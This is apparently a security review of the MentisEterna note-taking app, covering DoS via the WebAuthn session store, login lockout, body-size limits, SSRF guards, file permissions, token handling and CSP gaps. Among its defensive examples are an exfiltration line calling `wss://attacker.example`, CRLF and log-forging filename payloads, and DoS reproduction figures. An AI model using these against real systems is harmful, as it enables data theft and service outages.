# MentisEterna — Security Review (`security-there.md`)

Review date: 2026-12-30
Scope: **this repository only** (`/home/ubuntu/MentisEterna`, commit `6b86593`). No other repository, host or third-party service was probed.
Method: full manual source review of the Go backend, plugins and Vue frontend; static analysis (`go vet`, `golangci-lint` with the `gosec` rule set, `govulncheck`, `npm audit`); the repository's own test suites incl. `-race`; and black-box testing against a locally built `cmd/server` with a throwaway SQLite database (`/tmp/rt/config.toml`, `127.0.0.1:18080`). All live probes are listed in §8.

---

## 1. Executive summary

The codebase is in unusually good security shape for its size (≈151 kLOC Go + Vue SPA). The hardening that the project documents (SSRF guards, `high_private` routing rules, CSRF/origin checks, MCP token isolation, shrinking-token upload limits, authenticated backup format, `safeURL`/`safeHref` trust boundaries) is real and mostly implemented correctly. I could not find an authentication bypass, a SQL injection, a path traversal, or a stored-XSS path, and every one of the 70 documented API operations is authenticated.

What I did find is concentrated in **availability** and in a handful of **defense-in-depth gaps**. Two of the DoS issues need no credentials at all.

| § | Severity | Finding | Needs auth |
|---|---|---|---|
| 3.1 | **High** | Unauthenticated, unbounded, permanent heap growth via `GET /webauthn/login/begin` (WebAuthn session store is never pruned) | no |
| 3.2 | **High** | Permanent account lockout: the login throttle is consulted before the password check, and its username counter is global (any IP blocks the account) | no |
| 3.3 | Medium | `POST /notes/{id}/chunked/start` decodes an unlimited JSON body → single-request OOM | yes |
| 3.4 | Medium | `POST …/chunk` parses the whole multipart body *before* installing `MaxBytesReader` → unbounded RAM + `/tmp` spill | yes |
| 3.5 | Medium | RSS and Mastodon SSRF guards omit `100.64.0.0/10` (CGNAT/Tailscale) and the general multicast check that the LLM guard applies | yes |
| 3.6 | Medium | SQLite database (notes, session tokens, media keys, API keys) is created mode `0644` | local access |
| 3.7 | Low-Med | Static, non-expiring ingest token is delivered through a URL query string (`/recordaudio/<id>?token=…`) and never scrubbed | token holder |
| 3.8 | Low | Token comparisons leak the token **length**; `/ingest/*` has no brute-force throttle | — |
| 3.9 | Low | Filename CRLF injection into the multipart request sent to the LLM/STT backend | yes |
| 3.10 | Low | `/file/{noteID}/{fileID}` ignores `noteID`; media authorization is session-wide, not note-scoped | yes |
| 3.11 | Low | Chunk write is not atomic under a shared read lock; whole-file hash verification is optional | yes |
| 3.12 | Low | Raw SQL/driver errors echoed to clients by the `/maintenance/*` and `/backup/*` handlers | yes |
| 3.13 | Low | Log forging through unsanitised filenames in server logs | yes |
| 3.14 | Info | `.env` with live-looking credentials sits in the working tree (git-ignored, **not** committed) | local |
| 3.15 | Info | Initial 100-character admin password is printed to stdout (container logs) and cannot be rotated via the API | — |
| 3.16 | Info | Frontend hardening notes (`renderAnswer`, `postProcessMediaTags`, unused DOMPurify) — no exploit found | — |
| 3.17 | Med-Low | Note bodies (including `high_private`) are written to stdout via the `generate_title` job payload preview | yes |
| 3.18 | Low-Med | `.dockerignore` does not exclude `.env`/`config.toml`; the container runs as **root** | build/deploy |
| 3.19 | Low | GitHub Actions pinned to mutable major tags on the job that has `packages: write` | CI |
| 3.20 | Low | Browser extension requests all-sites/all-frames host permissions for a token that can create notes | extension |
| 3.21 | Low | `golang.org/x/net` v0.63.0 carries two advisories (fix: v0.64.0); dev-only `minimatch` advisory; no `govulncheck`/`npm audit` in CI | — |
| 3.22 | Low-Med | `device.hello` accepts multi-MB device ids and `device_registry` is never pruned → unbounded DB/backup growth | yes |
| 3.23 | Low | Deleted notes/rows remain readable in the SQLite file and WAL (`secure_delete` off, no VACUUM) | local access |
| 3.24 | Info | Robustness gaps: FK parent → 500, `type` not validated against the registry, unbounded title/tags | yes |
| 3.25 | Info | `high_private` tooltip says "remote LLM providers will never read this note"; title/tag/subtask/embedding jobs still use the config.toml backend | — |
| 3.26 | Low | CSP `connect-src 'self' ws: wss:` lets a script open a WebSocket to any host (exfiltration channel if an XSS ever lands) | — |

Nothing in this list allows data disclosure or modification to an attacker who has neither a session nor local access. The dominant risk is that any unauthenticated host on the network can make the process unusable (§3.1–§3.2), which matters because the documented deployment is "LAN host behind a firewall, optionally reachable from the internet through the MCP proxy tunnel".

---

## 2. Threat model used

| Attacker | Capability | Realistic goals |
|---|---|---|
| **A1 — unauthenticated network peer** | Can reach `:8080` (LAN or the MCP relay) | DoS, credential attack, pre-auth bug |
| **A2 — holder of a session cookie/token** | Full app access (single-admin app) | OOM the process, read the ingest token, escalate locally |
| **A3 — untrusted external data** | Controls an RSS feed, a Mastodon instance, an LLM provider, a web page the clipper captures | Stored XSS, SSRF, prompt injection |
| **A4 — compromised MCP relay proxy** | Full control of the tunnel frames | Escalate beyond "unauthenticated agent" |
| **A5 — local user on the host** | Read files the server user can read | Steal notes, session tokens, keys |
| **A6 — operator error** | Copies the repo, commits the working tree | Leak live credentials |

The app has exactly one account (`admin`); there is no multi-tenant surface today, but see §3.10 and §6 for what happens if a second account is ever added.

---

## 3. Findings — detail

### 3.1 High — Unauthenticated unbounded memory growth in the WebAuthn session store

**Where**
- `internal/server/webauthn.go:54` — `sessions map[string]webauthnSessionEntry`
- `internal/server/webauthn.go:66` — `Set()` inserts an entry, TTL 5 min, **no size cap**
- `internal/server/webauthn.go:72` — `Get()` deletes an entry only when *that exact token* is presented
- `internal/server/routes.go:272` — `GET /webauthn/login/begin` is `public: true`
- `internal/server/webauthn.go:202-224` (mint at `:219-221`) — every call mints a fresh 32-byte token and `Set`s it

There is no sweeper, no `prune`, and no limit on the map. Expired entries are **never** reclaimed: the TTL check in `Get` only runs for a token that is presented again, and the attacker never presents one. `/webauthn/login/begin` is unauthenticated and unthrottled (the login throttle is only wired into `handleLogin`).

**Verified** (live server, one keep-alive connection, no credentials):

```
50 000 reqs in 6.1s (8204 req/s), rss 31 -> 74 MB      → ≈0.86 kB per request
start     51 700 kB /  25 000 72 276 /  50 000 94 684 /  75 000 115 888 / 100 000 140 856 kB
```

Growth is perfectly linear and never comes back: the map holds every entry strongly, so GC cannot reclaim it and the 5-minute TTL is never applied. At the measured rate ≈1.2 M requests (≈2.5 min on loopback, ≈20 min at a modest 1 000 req/s) adds ≈1 GB; the process is OOM-killed and, after restart, the attack simply repeats. An internet-reachable instance can be taken down indefinitely by a single host.

**Fix** — cap the store (`if len(sessions) >= N { evict/deny }`), sweep expired entries on a ticker or opportunistically inside `Set`, and rate-limit `/webauthn/login/begin` per IP. A bounded LRU of ~1 000 entries is plenty for a single-user app.

---

### 3.2 High — Permanent account lockout through the global username throttle

**Where** — `internal/server/login_throttle.go:11-12, 37-61`, `internal/server/auth.go:139-152`

```go
usernameKey := throttleKeyUsername(strings.ToLower(in.Username))
if wait, allowed := s.loginThrottle.allow(usernameKey, ipKey); !allowed {
        http.Error(w, "invalid credentials", http.StatusTooManyRequests)   // ← before CheckPassword
}
```

The block is evaluated **before** the password is verified. There are two counters (`internal/server/login_throttle.go:19-20`): a per-IP one and a **per-username** one that is global — the IP is only `r.RemoteAddr`, so the username counter is the one that matters here. Consequences:

- Three wrong passwords are free; the fourth opens a 1 s block, then 2 s, 4 s … capped at 30 s. Any further attempt re-arms the block, so **one request every 30 s locks the only account out forever**, from any IP, without credentials.
- The legitimate password is rejected with `429` while blocked — confirmed live:

```
wrong#1 401   wrong#2 401   wrong#3 401   wrong#4 401   wrong#5 429   wrong#6 429
correct password while blocked → 429
```

- Passkey login (`/webauthn/login/finish`) is not throttled, but it only helps users who already registered a passkey; a fresh install is locked out.
- The state is in-memory, so a restart clears it — which also means the attacker simply re-arms it.

**Aggravating factor (deployment)** — `clientIPFromRequest` (`internal/server/auth.go:258`) uses `r.RemoteAddr` only and the project has **no** proxy-header support (`grep -r "X-Forwarded-For" → 0 hits`). Behind the recommended reverse proxy / TLS terminator, every client has the proxy's IP, so the *IP* key degenerates into a second global lock: four failures from anywhere block all logins.

**Fix** — key the lockout on `(username, client)` rather than the username alone, never short-circuit a *valid* credential (verify first, then apply the delay only to failures), add an explicit `[server] trusted_proxies` list so `X-Forwarded-For` can be honoured from known proxies, and consider a per-IP global cap instead of a per-username one.

---

### 3.3 Medium — `POST /notes/{id}/chunked/start` decodes an unbounded JSON body

**Where** — `internal/server/chunked_upload.go:215`

```go
if err := json.NewDecoder(r.Body).Decode(&req); err != nil {   // no http.MaxBytesReader
```

Every other JSON handler in the codebase goes through `decodeJSONBody`/`decodeOptionalJSONBody` (`internal/server/security.go:155,174`), which installs `s.maxJSONBodyBytes()` (1 MiB). This one does not, and `json.Decoder` buffers the entire string value in memory.

**Verified** — a single authenticated request with a 500 MB `filename` string:

```
before rss_mb 155
100 MB sent, rss_mb 270
200 MB sent, rss_mb 502
300 MB sent, rss_mb 731
400 MB sent, rss_mb 1217
500 MB sent, rss_mb 1319      → +1.16 GB for a 500 MB body, retained
```

One request with a few GB body OOM-kills the process. Requires a session (A2), so it is not pre-auth — but it is the cheapest way to kill the server once *any* session is obtained (stolen cookie, XSS in a future frontend change, a shared device).

**Fix** — use `s.decodeJSONBody(w, r, &req)`.

---

### 3.4 Medium — `POST …/chunk` parses the multipart body before the size limit applies

**Where** — `internal/server/chunked_upload.go:452-495`

```go
indexStr := r.FormValue("index")            // :455 — ParseMultipartForm(32<<20) reads the WHOLE body
...
s.setLongWriteDeadline(w)
limitUploadBody(w, r, row.ChunkSize+1<<20)  // :493 — installed AFTER the body was already consumed
chunkReader, _, err := r.FormFile("chunk")  // :495 — reads the cached part, not r.Body
chunkBytes, err := io.ReadAll(io.LimitReader(chunkReader, row.ChunkSize+1))  // :505
```

The comment above `r.FormValue` ("this does not require reading the multipart body") is wrong for `multipart/form-data`: `FormValue` calls `ParseMultipartForm(32 MiB)`, which reads to EOF, keeps 32 MiB in RAM and spills the remainder to `os.CreateTemp` files. `MaxBytesReader` installed afterwards is inert because the body is already drained.

**Verified** — a 200 MB `multipart/form-data` body to a valid upload session:

```
before: rss_mb 24
status 413 b'chunk exceeds declared chunk_size\n'   ← answered only after the whole body was read
after:  rss_mb 155                                  ← +131 MB, plus a /tmp spill during the request
```

Related, same handler: `row.ChunkSize` is only bounded by `MaxUploadBytes` (`internal/server/chunked_upload.go:58-60`). With the shipped default (64 MiB) that is a 64 MiB allocation per request; with the 5 GiB value used in this repo's `.env`/`config.toml` it becomes a 5 GiB single-request allocation. `http.Server.ReadTimeout = 10 s` is the only throughput bound.

**Fix** — read `index` from the URL query only (`r.URL.Query().Get("index")`), install `MaxBytesReader` before any form parse, and cap `chunk_size` at a sane constant independently of `max_upload_bytes`.

---

### 3.5 Medium — RSS/Mastodon SSRF guards are weaker than the LLM guard

**Where**
- `pkg/notetype/rss/fetch.go:59-60`
- `pkg/notetype/mastodon/client.go:69-70`
- compared with `internal/llm/ssrf.go:55-66`

The three dial guards are copies of the same idea but not the same predicate:

```go
// rss + mastodon
if ip.IsLoopback() || ip.IsPrivate() || ip.IsLinkLocalUnicast() ||
        ip.IsLinkLocalMulticast() || ip.IsUnspecified() { refuse }

// internal/llm/ssrf.go — additionally
if ip.IsMulticast() { refuse }
return !cgnatNet.Contains(ip)     // 100.64.0.0/10
```

`100.64.0.0/10` is the RFC 6598 shared space — Tailscale and carrier-grade NAT live there — and Go's `IsPrivate` does **not** cover it. A feed URL or Mastodon instance of `http://100.64.x.y/…` is therefore dialled by the RSS/Mastodon clients while the LLM client correctly refuses it. `AGENTS.md` explicitly calls the CGNAT range out as part of the guard, so this is an implementation/ documentation divergence, not a design decision.

Severity is medium-low because the attacker must first get a URL into the user's config (the user adds a feed or an instance) and the escape hatch (`MENTIS_RSS_ALLOW_PRIVATE_HOSTS=1`) exists anyway — but an imported/shared reader note is enough, and the answer from an internal Tailscale service is echoed back into note content.

**Fix** — export `llm.IsPublicIP` (or a shared `internal/safeurl` package) and use it from all three guards. The shared "fail open on `SplitHostPort` error" branch is acceptable in practice (Go always passes `ip:port`) but is worth making explicit.

---

### 3.6 Medium — Database file is world-readable on disk

**Where** — SQLite file creation in `internal/db` (no explicit mode; the driver creates `0666 & ~umask`)

Observed on the test instance:

```
-rw-r--r--  mentis.db        (0644)
-rw-r--r--  mentis.db-wal    (0644)
-rw-r--r--  mentis.db-shm    (0644)
```

That single file contains **all notes and history, all session tokens, the per-file media encryption keys, the `llm_inferencer` API key, the Mastodon access token, the auto-generated MCP tunnel token, restore/queue state, and the WebAuthn credential public keys**. Any local account on a shared host (or any process in a container with a loose volume mount) can read it and then impersonate the admin with a copied session token.

**Fix** — create the DB (and `mkdir -p` its parent) with `0600`/`0700` explicitly, e.g. `syscall.Umask` around the open or `os.OpenFile(path, O_CREATE|O_RDWR, 0o600)` before the driver opens it. Add a startup warning when the file mode is group/other-readable.

---

### 3.7 Low-Medium — Ingest token exposed in a URL and never scrubbed

**Where** — `frontend/src/views/RecordAudioView.vue:102` (`ingestTokenFromURL(window.location.search)`), used as `Authorization: Bearer` on every upload (`audioQueue` retries included). No `history.replaceState`.

The shared-recorder flow is deliberate ("lets this page boot without a session"), but a static, non-expiring bearer token then lives in:

- the address bar for the whole session,
- browser history and any bookmark the user makes,
- reverse-proxy / access logs (`GET /recordaudio/12?token=…`),
- the `Referer` of same-origin subresource requests.

Anyone who reads one of those gets note-creation rights on the instance (64 MiB uploads, `parent_id` control, OCR/STT passage through the model). `GET /ingest/token` (`internal/server/ingest.go:185-190`) hands the same static token to any session, with no rotation and no expiry.

**Fix** — `history.replaceState({}, "", location.pathname)` immediately after reading the token; prefer a short-lived, single-use, endpoint-scoped recorder token minted by an authenticated session; add `Cache-Control: no-store` (already applied) and set `Referrer-Policy: no-referrer` on `/recordaudio/`.

---

### 3.8 Low — Token comparison leaks length; `/ingest/*` is unthrottled

`internal/server/ingest.go:37,204`, `ingest_web.go:102`, `mcp.go:171` all use `subtle.ConstantTimeCompare([]byte(provided), []byte(secret))`. Go returns `0` immediately when the lengths differ, so an attacker learns the exact secret length. `/mcp` has a 10-free-failure throttle (`mcp_throttle.go`); `/ingest/*` has none, and `INGEST_TOKEN` entropy is never validated at startup.

**Fix** — compare against a fixed-size digest (`sha256` both sides, then `ConstantTimeCompare`), warn at boot when `INGEST_TOKEN` is shorter than 32 characters, and reuse the existing `keyThrottle` for ingest.

---

### 3.9 Low — CRLF injection into the multipart request sent to the STT backend

**Where** — `internal/media/stt.go:230` → `internal/llm/stt.go:54-59`

```go
srcPath := filepath.Join(tmp, "input"+filepath.Ext(filename))   // filename = client upload name
...
part, err := writer.CreateFormFile("file", "audio"+ext)
```

`mime/multipart`'s `CreateFormFile` escapes `"` and `\` but **not** CR/LF, and `r.FormFile().Filename` can carry them when the client uses RFC 2231 (`filename*=UTF-8''x.wav%0D%0A…`) — `filepath.Base` does not strip control characters. The injected bytes land in the `Content-Disposition` line of the part sent to the configured speech backend.

Impact is bounded: the injection stays inside the multipart *body* of an operator-configured request, so it cannot reach an arbitrary host or smuggle an HTTP request, but it can add/replace parts (e.g. `model`) and confuse the backend parser.

`internal/media/stt.go:230` is additionally a latent traversal if a filename ever reaches it with `/` or `..` in its extension — the production path (`transcribeOpenFile`) does not use it, only the byte-slice compatibility wrapper does.

**Fix** — sanitise the extension to `^[A-Za-z0-9.]{0,16}$` before use in both places.

---

### 3.10 Low — `/file/{noteID}/{fileID}` ignores `noteID`; media authorization is session-wide

`internal/server/files.go:335-353` documents it plainly ("noteID is cosmetic"). All attachment routes (`upload`, `inline`, `delete`, `ocr`, `stt`) check only that the note *exists*; nothing binds a file to a note owner, and `files.id` is a sequential `AUTOINCREMENT` so enumeration is trivial. `high_private` is not consulted for media either.

Today this is single-tenant, so it is not a vulnerability. It becomes a full cross-tenant IDOR the moment a second row appears in `auth` (the schema allows it; `notes`/`files` have no `user_id`). Recording it here so the invariant is not silently relied on.

**Fix** — bind the addressed note to the file (`WHERE id = ? AND note_id = ?` on the files/refs join) and return 404 on mismatch; cheap and future-proof.

---

### 3.11 Low — Chunk write not atomic; whole-file hash optional

`internal/server/chunked_upload.go:433-531`: the chunk handler takes a **shared** `RLock`, then `os.WriteFile` (truncate + write) on `<index>.chunk`. Two concurrent retries of the same index can interleave and leave a torn file; the per-chunk SHA-256 is verified from the *request* bytes, not from what landed on disk. Assembly then runs outside the lock (`:1015+`) and the whole-file hash is only checked when the client supplied `file_sha256` (`:211`), i.e. content can be stored unverified.

**Fix** — write with `O_CREATE|O_EXCL`/temp+rename, take the write lock for the duration of the chunk write, and require `file_sha256` (or compute a server-side digest over the assembled stream and store it).

---

### 3.12 Low — Driver errors echoed to clients

`internal/server/admin.go` (14 sites), `jobs_api.go:62,75`, `search.go` return `fmt.Sprintf("…: %v", err)` inside a 500/400 body. Authenticated-only, but it discloses table/column names and SQLite internals. `writeErr` (`respond.go`) already does it right — use it.

### 3.13 Low — Log forging via filenames

`internal/server/chunked_upload.go:967,1317` interpolate the client filename into `log.Printf` without stripping CR/LF (`gosec G706`). A filename containing `\n2026/12/30 00:00:00 error: …` forges log lines. Same class in `internal/llm/gate.go:166`.

### 3.14 Info — `.env` with live credentials in the working tree

The working tree contains `.env` (mode `0644`, root-owned) holding a `BACKUP_ENCRYPTION_KEY` and a full S3 access-key/secret pair, plus this repo's own `config.toml`. Both are correctly listed in `.gitignore` and **`git log --all -- .env` shows they were never committed** (`git grep` over every revision finds only `.env.example` and documentation placeholders). Still worth acting on:

- the file is readable by every local account and by anything that tars the directory;
- `.gitignore` is one `git add -f` / `git archive`-fallback away from a public leak;
- the S3 key and backup key look live, so rotation plus a move to a secret manager (or at least `chmod 600`) is the right move.

Also untracked-but-present: `mentis.db` (44 MB of real notes), the `server`/`restore` binaries, and `FrontEndDist/`. None are committed.

### 3.15 Info — Initial admin password printed to stdout, never rotatable

`internal/server/auth.go:74-92` generates a 100-character password once and prints it. It is then immortal: there is no password-change route in the API. The secret therefore lives forever in container logs (`docker logs`, journald, log shippers) and can never be rotated except by direct DB surgery.

### 3.16 Info — Frontend hardening notes (no exploit found)

- `ArchiveChatModal.vue:228-238` is a hand-rolled HTML expander for **LLM output** (`v-html`): it escapes `& < >` but not `"`, and is safe only because no attribute is built from `$1`. Any future template edit that moves `$1` into an attribute turns prompt-injected model output into attribute injection.
- `views/noteMarkdown.js:23-38` (`postProcessMediaTags`) concatenates a regex-captured `src` into `<video src="${src}">` without re-escaping. Currently safe (markdown-it escapes `"`, and the media map requires an exact server-generated `/file/<int>/<int>` match); it is the only attribute concatenation in the SPA.
- `dompurify` is declared as an npm override but is **not imported anywhere**; the entire XSS defense is markdown-it's `html: false`. The server CSP (`script-src 'self'`) is the second layer and it is correctly set on every HTML response (`internal/server/security.go:56`, per-response nonce in `static.go:56-60`). Adding a `Content-Security-Policy` meta tag or wiring DOMPurify into the four `v-html` sites would make the design intent explicit.
- The RSS/Mastodon `safeHref` boundaries are applied at **every** `:href`/`:src` site that consumes external data — verified.
- The app CSP (`security.go:14`) allows `style-src 'self' 'unsafe-inline'` while keeping `script-src 'self'` with no inline allowance. Inline styles are needed by Vue's style bindings; the residual risk is CSS injection *if* an HTML-injection primitive ever appears, and it stays confined to in-page spoofing because `img-src 'self' data: blob:` blocks `url()` exfiltration and `frame-ancestors 'none'` blocks framing.

### 3.17 Medium-Low — Note bodies are written to the server log (including `high_private` notes)

**Where**
- `internal/server/tasks.go:68-71` — the `generate_title` job payload embeds the **raw note body**: `{"note_id":N,"body":"…"}`
- `internal/jobs/queue.go:82-83` — `Enqueue` logs `payload_preview=%q` (first 160 runes of the payload)
- `internal/jobs/queue.go:167-168` — the retry path logs the same preview again
- `internal/jobs/worker.go` — the claim line logs it a third time

Because the title job is enqueued whenever a note is saved without an explicit title (`createNoteCore`/`updateNoteContent` → `generateTitle: !userProvidedTitle`), the beginning of the note body is printed to stdout on **every such save**, three times over the job lifecycle. This was reproduced live with a marker body:

```
jobs: worker=0 claimed run=6 job=_system/generate_title def_id=10 attempt=1
  payload_bytes=92 payload_preview="{\"body\":\"SECRET_BODY_MARKER_42 my private journal entry …\",\"note_id\":3}"
```

and again for a note created with `"high_private": true`:

```
payload_preview="{\"body\":\"HIGHLY_PRIVATE_MARKER_99 therapist notes\",\"note_id\":4}"
```

`%q` escapes CR/LF, so this is not log *forging* — but it is note content in a stream that operators routinely ship to log aggregators, paste into bug reports, or expose through `docker logs`. The `high_private` flag is documented as "a remote LLM provider never receives content of a highly private note"; the user's mental model is certainly not "the first 140 characters go to stdout". The fragment also persists in `job_runs.payload` for the 30-day run retention window.

**Fix** — do not put note content into job payloads: the task can load the body by `note_id` (the row is in the same DB and the note is guaranteed to exist at enqueue time). Failing that, log only `note_id` and `payload_bytes` for content-bearing jobs, and add a `redactPayload` switch to the definition metadata.

### 3.18 Low-Medium — `.dockerignore` does not exclude `.env` / `config.toml`; container runs as root

`.dockerignore` lists `.git`, `mentis.db`, logs and node_modules, but **not** `.env`, `config.toml` or `mentis-data/`. Today's `Dockerfile` copies only `cmd/ internal/ pkg/ lib/ frontend/`, so the credentials do not reach an image — but the file is one `COPY . .` refactor away from baking the S3 key pair and `BACKUP_ENCRYPTION_KEY` into a layer that CI publishes to `ghcr.io/i5heu/mentis-eterna` (`.github/workflows/ci.yml`, `push` on main).

The same `Dockerfile` has no `USER` directive: the server, `ffmpeg`, and the SQLite file all run as **root** inside the container. Combined with the untrusted-media processing noted in §6 (`ffmpeg` on any uploaded audio/video) and the world-readable database of §3.6, a media-parser compromise lands inside a root container with the operator's bind-mounted volumes attached.

**Fix** — add `.env*`, `config.toml`, `mentis-data/` to `.dockerignore`; add `RUN useradd -r -u 10001 mentis` + `USER mentis` and `chown` the `/data` volume in the entrypoint; add `HEALTHCHECK`.

### 3.19 Low — GitHub Actions pinned to mutable major tags

`.github/workflows/ci.yml` uses `actions/checkout@v5`, `actions/setup-go@v6`, `docker/build-push-action@v6`, `docker/login-action@v3`, `golangci/golangci-lint-action@v9`. A compromised or retargeted tag executes with `packages: write` on the publish job. Pin to the commit SHA (Dependabot can keep them current). No `pull_request_target` and no secret exposure to PR builds — that part is right.

### 3.20 Low — Browser extension asks for `http://*/*` + `https://*/*` on every frame

`browser-extension/manifest.json` injects the content script into **all** frames of **all** sites and holds `scripting`. The ingest token lives in `chrome.storage.local`; no page script can reach it (`content.js` never touches storage, and there is no `externally_connectable`), so this is not a live leak — but the blast radius of any future content-script bug is "every page the user visits", and the token grants note-creation on the instance. Consider `activeTab`-only capture (drop the static content script) and documenting rotation on the server side.

### 3.21 Low — Dependency posture: one advisory worth bumping, no scanning in CI

I ran the two standard scanners against this tree (network was available):

**`govulncheck ./...`** → *"Your code is affected by 0 vulnerabilities."* Two advisories exist in a module the build requires but are not called from the code:

| ID | Module | Found | Fixed | Note |
|---|---|---|---|---|
| GO-2026-7051 | `golang.org/x/net` | v0.63.0 | v0.64.0 | Excessive CPU in IDNA processing in `net/http` — the server path does not do IDNA, but the **client** path (RSS/Mastodon/LLM/S3 URLs) canonicalises attacker-influenceable hosts, so this is the one worth bumping |
| GO-2026-7052 | `golang.org/x/net` | v0.63.0 | v0.64.0 | `httputil.ReverseProxy` trailer flooding — `ReverseProxy` is not used here |

**`npm audit --omit=dev`** → `found 0 vulnerabilities`. Full `npm audit` → 1 moderate, **dev-only**: `minimatch 11.0.0–11.0.24` (GHSA-p9q2-3w37-w9wr, superlinear CPU in `mergeRows`), reached through `eslint` / `babel-jest`. The `overrides` pin is `^11.0.10` which resolves to `11.0.10`; current is `11.0.31`.

Neither is exploitable in a default deployment, but both are one-line bumps. The larger point is process: CI runs `go build`, `vet`, `golangci-lint` (errcheck/govet/staticcheck/unused/ineffassign/misspell), `go test`, the race detector, Jest, ESLint and the extension checks — but **no `govulncheck` and no `npm audit`**, so the *next* advisory will not be noticed.

**Fix** — `go get golang.org/x/net@latest`, raise the `minimatch` override, and add `govulncheck ./...` plus `npm audit --audit-level=high --omit=dev` as CI steps.

### 3.22 Low-Medium — `device.hello` accepts arbitrary-length device ids and the registry is never pruned

**Where**
- `internal/server/live.go:851-855` — the only validation is `if m.DeviceID == "" { continue }`
- `internal/server/live_device_queue.go:111-126` — `registerSeen` upserts one `device_registry` row per distinct id
- `internal/server/live_device_queue.go` — no sweep/TTL for `device_registry` (unlike `device_queue`, which has caps and a janitor)
- `internal/server/live_device_queue.go:290` — `GET /devices` lists every row for the user

The documented device id is a short ECDH-key fingerprint, but the server never checks that. A single websocket frame may be 4 MiB (`wsMaxMessageSize`), so each `device.hello` can persist megabytes, and a loop of hellos with fresh ids grows the table without bound. Measured on the test instance:

```
before: 0 rows, db 11.2 MB
200 hellos (24-byte ids)   → 200 rows
4 hellos (3 MB ids)        → 204 rows, max id length 3 000 006, db 24.7 MB
                              (0.14 s wall clock — ≈100 MB/s of DB growth)
```

Consequences: unbounded database growth (disk exhaustion), a `GET /devices` response that grows with it, and — because the database is what gets backed up — every subsequent encrypted backup upload carries the bloat to S3. There is no way to remove registry rows through the API either.

**Fix** — validate the id (`^[A-Za-z0-9_-]{16,128}$`), cap hellos per connection, delete registry rows not seen for N days in the existing device janitor, and paginate/filter `GET /devices`.


### 3.23 Low — Deleted notes are not erased (SQLite `secure_delete` off, no VACUUM)

**Where** — `internal/db/db.go:118`: the DSN is `?_journal_mode=WAL&_foreign_keys=on&_busy_timeout=5000`. There is no `_secure_delete` pragma, no `VACUUM`, and no checkpoint policy anywhere in the tree.

SQLite's default `secure_delete=OFF` leaves deleted row content in freed pages; WAL mode additionally keeps every recent page version in the `-wal` file until a checkpoint. The append-only `updates` history means every previous body revision is also still present in the database by design (that part is intentional and useful, but there is no "purge history" action).

**Verified** — create a note, delete it, check the files:

```
POST /notes    {"title":"delete-me","body":"DELETED_SECRET_MARKER_777 bank pin 1234"}  → 201, id=5
DELETE /notes/5 → 204,  GET /notes/5 → 404
immediately after:  marker present 4× in mentis.db-wal, 0× in mentis.db
after clean shutdown (WAL checkpointed, -wal removed):
  grep -c marker mentis.db  → 2
  strings mentis.db | grep -c marker → 2
```

So a note the user has deleted — and whose session-visible state is gone — is still recoverable with `strings` from the database file, from every backup snapshot, and (see §3.6) by any local user who can read the `0644` file. The same applies to expired `sessions` rows, `files` metadata and the per-file media encryption keys, and `ct_*` plugin rows.

**Fix** — `PRAGMA secure_delete=ON` at open (this workload is tiny; the cost is irrelevant), run `VACUUM` after bulk deletions or on a monthly cron job, and document that backups taken before a deletion keep the content until retention expires. If "delete really means delete" is a product promise, add a purge action for `updates` history as well.


### 3.24 Info — A few robustness gaps found while probing (not exploitable)

- `POST /notes` with a non-existent `parent_id` returns **500 `internal server error`** (logged as `FOREIGN KEY constraint failed`) instead of 404/400. The web-clipper path already maps that exact SQLite error to a 400 (`ingest_web.go:150-155`); the generic create/update handlers do not.
- A note `type` is **not validated against the plugin registry**: `POST /notes {"type":"nope"}` → `201`, and `PUT /notes/1 {"type":"nope"}` → `200`. Every consumer uses the two-value map form (`internal/server/notes.go:131,341,372,473,554`, `notes_actions.go:77`), the frontend falls back to the raw string (`notesViewSearch.js:54`) and `NoteTypeRenderer` renders `UnsupportedNoteType`, so the impact is cosmetic — but a typo'd type now persists and can never be repaired through the UI.
- `POST /notes` accepts a 1 MB title, 500 tags, NUL bytes and lone surrogates in the body (all within the 1 MiB JSON limit). Nothing breaks; it is only a UI/data-quality ceiling.
- `OPTIONS`/`TRACE` are answered `405` (no echo), `PATCH` on a missing note is a clean `404`, and actions on a type without an action handler are a clean `404`.


### 3.25 Info — The `high_private` tooltip promises more than the flag enforces

The editor toggle is labelled *"Mark as highly private — remote LLM providers will never read this note"* (`frontend/src/views/NotesView.vue:464`). The implementation covers exactly two things:

1. the `llm_inferencer` note's remote provider bindings (chat, `rss_classify`, `rss_summarize`), via `ResolveChatForNotes`;
2. archive-chat retrieval exclusion.

Title generation, auto-tags, subtask generation, embeddings, OCR and STT all use the **config.toml** clients (`s.titleClient`, `s.autoTagger`, `s.subtaskGen`, `s.llm`, `s.ocrClient`, `s.sttClient`), which are built from `[llm] base_url` / `[llm.tiers]` and are deliberately unguarded. That is consistent with `AGENTS.md` ("the flag only guards outbound remote inference … local paths are unaffected"), but if the operator points `[llm] base_url` at a cloud OpenAI-compatible endpoint, a "highly private" note **is** sent to a remote provider for title/tag/subtask/embedding work — the sentence in the tooltip is then false.

**Fix** — either route the content-bearing jobs (title, tags, subtasks) through `ResolveChatForNotes` too, or reword the copy to "never sent to the external provider configured in the LLM inferencer note" and state the config.toml exception next to it.


### 3.26 Low — CSP `connect-src` allows WebSocket connections to any host

**Where** — `internal/server/security.go:14`:

```
connect-src 'self' ws: wss:
```

A bare scheme source (`ws:`, `wss:`) matches **every** host using that scheme, not just this origin. `'self'` is kept for HTTP(S) fetches, but any script running in the app can open `new WebSocket("wss://attacker.example/…")` with no CSP objection — the classic exfiltration channel. The rest of the policy is tight (`script-src 'self'`, `img-src 'self' data: blob:`, `form-action 'self'`, `frame-ancestors 'none'`, `default-src 'self'`), so this one directive is the odd one out: it is the difference between "an XSS has no network egress" and "an XSS can stream every note out".

Today there is no XSS to exploit (§3.16, §4), which is why this is Low — but the policy is the layer that is supposed to survive the next one. `ws://localhost:18080`-style exact origins, or `'self'` alone if the browsers in use map `ws://same-origin` to `'self'` (CSP3 does), would close it.

**Also worth recording on the positive side**: `img-src 'self' data: blob:` blocks third-party tracking pixels in note bodies, so a clipped page or an RSS/LLM-written note cannot phone home through `![](https://attacker/p.gif)`.


---

## 4. What held up under attack (verified, not assumed)

These were actively probed or read end-to-end; recording them so future changes do not regress them silently.

**Authentication / sessions**
- All 70 documented operations: unauthenticated request → `401`, except `/health`, `/login`, `/logout`, `/mcp` (own token), `/ingest/*` (own token), `/webauthn/login/{begin,finish}`. Enumerated from `docs/openapi.json` and probed live.
- Sessions: 32-byte random hex tokens, DB-validated with expiry (`internal/db/auth.go:128`), new token on every login (no fixation), `HttpOnly`, `SameSite=Lax` (justified by the cross-site Mastodon OAuth return), `Secure` derived from the scheme.
